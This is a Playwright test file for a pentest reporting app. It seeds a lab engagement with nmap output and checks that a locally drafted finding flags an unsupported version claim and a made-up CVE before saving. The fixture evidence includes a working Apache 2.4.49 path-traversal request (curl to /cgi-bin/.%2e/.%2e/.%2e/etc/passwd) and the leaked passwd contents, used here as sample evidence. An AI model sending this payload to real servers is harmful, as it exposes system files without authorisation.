import { expect, test, type Page } from "@playwright/test";
import { primePreferences, waitForAppReady } from "./helpers";

/* A finding drafted from selected evidence by the fixture model: the guard's
   flags are said in words, the tester resolves them, and the saved finding
   links its evidence and says it was drafted by a local model. */

const NMAP = `Nmap 7.94 scan report for 10.0.5.12
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.5
8080/tcp open  http    Apache httpd 2.4.49 ((Unix))`;
const RESPONSE = `GET /cgi-bin/.%2e/.%2e/.%2e/etc/passwd HTTP/1.1
Host: 10.0.5.12:8080

HTTP/1.1 200 OK
Server: Apache/2.4.49 (Unix)
Content-Type: text/plain

root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin`;

const UNSUPPORTED = "The same host also serves nginx 1.18.0 on port 8080.";
const FAKE_CVE = "The server is vulnerable to CVE-2021-99999.";

const DRAFT = {
  title: "Path traversal in Apache httpd 2.4.49 on 10.0.5.12",
  severity: "critical",
  severityReason: { text: "An unauthenticated request read /etc/passwd.", cites: ["E2"] },
  description: [
    { text: "Port 8080/tcp on 10.0.5.12 runs Apache httpd 2.4.49.", cites: ["E1"] },
    { text: "A request for /cgi-bin/.%2e/.%2e/.%2e/etc/passwd returned the file's contents.", cites: ["E2"] },
    { text: UNSUPPORTED, cites: ["E1"] },
    { text: FAKE_CVE, cites: ["E1"] },
  ],
  impact: [{ text: "An attacker can read any file the web server user can read.", cites: ["E2"] }],
  remediation: [
    { text: "Upgrade Apache httpd to a release that fixes the traversal.", cites: [] },
    { text: "Until then, block encoded dot segments in front of 8080/tcp.", cites: ["E1"] },
  ],
  affected: ["http://10.0.5.12:8080/cgi-bin/.%2e/.%2e/.%2e/etc/passwd"],
  cwe: [],
};

async function seed(page: Page, draft: object) {
  await page.addInitScript(
    ({ nmap, response, draft }) => {
      const K = "contextos.v1.";
      const at = Date.now() - 60_000;
      const set = (name: string, rows: unknown[]) => localStorage.setItem(K + name, JSON.stringify(rows));
      set("engagements", [
        {
          id: "eng-draft",
          title: "Intranet web server",
          kind: "web",
          purpose: "training_lab",
          status: "active",
          clientLabel: "",
          contacts: [],
          notes: "",
          tags: [],
          demo: false,
          createdAt: at,
          updatedAt: at,
        },
      ]);
      set("targets", [
        { id: "t-1", engagementId: "eng-draft", raw: "10.0.5.12", normalized: "10.0.5.12", kind: "ip", createdAt: at, updatedAt: at },
      ]);
      const evidence = (id: string, title: string, content: string) => ({
        id,
        engagementId: "eng-draft",
        kind: "output",
        title,
        content,
        path: "",
        sha256: "",
        capturedAt: at,
        source: "manual",
        sensitivity: "normal",
        includeInReport: true,
        demo: false,
        createdAt: at,
      });
      set("evidence", [
        evidence("ev-nmap", "nmap -sV -p 22,8080 10.0.5.12", nmap),
        evidence("ev-http", "curl --path-as-is http://10.0.5.12:8080/cgi-bin/.%2e/.%2e/.%2e/etc/passwd", response),
      ]);
      (window as unknown as { __QUTRA_COMPLETE_ONCE__: () => string }).__QUTRA_COMPLETE_ONCE__ = () =>
        JSON.stringify(draft);
    },
    { nmap: NMAP, response: RESPONSE, draft },
  );
}

async function openDraft(page: Page) {
  await page.goto("/#/lab?e=eng-draft&view=evidence");
  await waitForAppReady(page);
  const main = page.locator("main");
  await main.getByRole("checkbox", { name: "Select nmap -sV -p 22,8080 10.0.5.12" }).check();
  await main.getByRole("checkbox", { name: /^Select curl/ }).check();
  await main.getByRole("button", { name: /Draft a finding with Qutra/ }).click();
  const dialog = page.getByRole("dialog", { name: "Draft a finding" });
  await expect(dialog.getByText(DRAFT.description[0].text)).toBeVisible();
  return dialog;
}

test("a draft from selected evidence is flagged, resolved, saved and linked", async ({ page }) => {
  await primePreferences(page, { privateToolsEnabled: true });
  await seed(page, DRAFT);
  const dialog = await openDraft(page);

  // The evidence as it was sent, and why each flagged sentence is flagged.
  await expect(dialog.getByRole("region", { name: "Evidence sent" }).getByText("E2", { exact: true })).toBeVisible();
  const unsupported = dialog.getByTestId("draft-sentence").filter({ hasText: UNSUPPORTED });
  const fakeCve = dialog.getByTestId("draft-sentence").filter({ hasText: FAKE_CVE });
  await expect(unsupported).toContainText("1.18.0 does not appear in E1.");
  await expect(fakeCve).toContainText("CVE-2021-99999 is not in the evidence or the dependency audit.");
  await expect(dialog.getByText("Flags to resolve before saving: 2")).toBeVisible();
  const save = dialog.getByRole("button", { name: "Save as finding" });
  await expect(save).toBeDisabled();

  // A long affected URL wraps inside its column.
  const affected = dialog.locator(".draft-values li").filter({ hasText: DRAFT.affected[0] });
  const column = await dialog.locator(".draft-review").boundingBox();
  const box = await affected.boundingBox();
  expect(box!.x + box!.width).toBeLessThanOrEqual(column!.x + column!.width);

  await page.screenshot({ path: "test-results/drafting-flagged.png" });

  // Resolve: remove one, mark the other as checked.
  await fakeCve.getByRole("button", { name: /^Remove:/ }).click();
  await unsupported.getByRole("button", { name: /^Checked by me:/ }).click();
  await expect(dialog.getByText("Every flag is resolved. The finding can be saved.")).toBeVisible();
  await save.click();

  // The finding opens in its inspector, linked to both entries.
  const record = page.locator(".lab-record");
  await expect(record.getByRole("heading", { name: DRAFT.title })).toBeVisible();
  await expect(page.getByTestId("finding-provenance")).toHaveText(
    "Drafted by a local model (fixture), reviewed by you",
  );
  await record.getByRole("tab", { name: "Evidence" }).click();
  await expect(record.getByText("nmap -sV -p 22,8080 10.0.5.12")).toBeVisible();
  await expect(record.getByText("curl --path-as-is http://10.0.5.12:8080/cgi-bin/.%2e/.%2e/.%2e/etc/passwd")).toBeVisible();
  await page.screenshot({ path: "test-results/drafting-saved.png" });
});

test("the review panel in the dark theme, with one flagged sentence", async ({ page }) => {
  await primePreferences(page, {
    privateToolsEnabled: true,
    theme: "system",
    packId: "hud",
    themeMode: "dark",
    material: "none",
  });
  await page.setViewportSize({ width: 1440, height: 900 });
  await seed(page, { ...DRAFT, description: DRAFT.description.slice(0, 3) });
  const dialog = await openDraft(page);
  await expect(dialog.getByText("Flags to resolve before saving: 1")).toBeVisible();
  await page.screenshot({ path: "test-results/drafting-panel.png" });
});
